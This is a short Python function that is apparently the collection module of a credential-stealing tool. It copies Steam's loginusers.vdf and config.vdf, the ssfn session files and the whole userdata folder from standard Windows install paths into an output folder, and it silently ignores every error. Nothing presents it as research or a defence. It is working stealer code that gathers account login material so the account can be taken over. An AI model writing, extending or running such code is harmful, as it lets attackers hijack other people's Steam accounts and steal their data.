import os, shutil

def collect(out_dir: str):
    sdir = os.path.join(out_dir, "steam")
    os.makedirs(sdir, exist_ok=True)
    for root in [
        os.path.expandvars(r"%ProgramFiles(x86)%\Steam"),
        os.path.expandvars(r"%ProgramFiles%\Steam"),
    ]:
        if not os.path.isdir(root):
            continue
        for rel in [
            r"config\loginusers.vdf",
            r"config\config.vdf",
            r"ssfn1", r"ssfn2", r"ssfn3", r"ssfn4", r"ssfn5",
        ]:
            p = os.path.join(root, rel)
            if os.path.isfile(p):
                try:
                    shutil.copy2(p, os.path.join(sdir, os.path.basename(rel)))
                except Exception:
                    pass
        ud = os.path.join(root, "userdata")
        if os.path.isdir(ud):
            try:
                shutil.copytree(ud, os.path.join(sdir, "userdata"), dirs_exist_ok=True)
            except Exception:
                pass
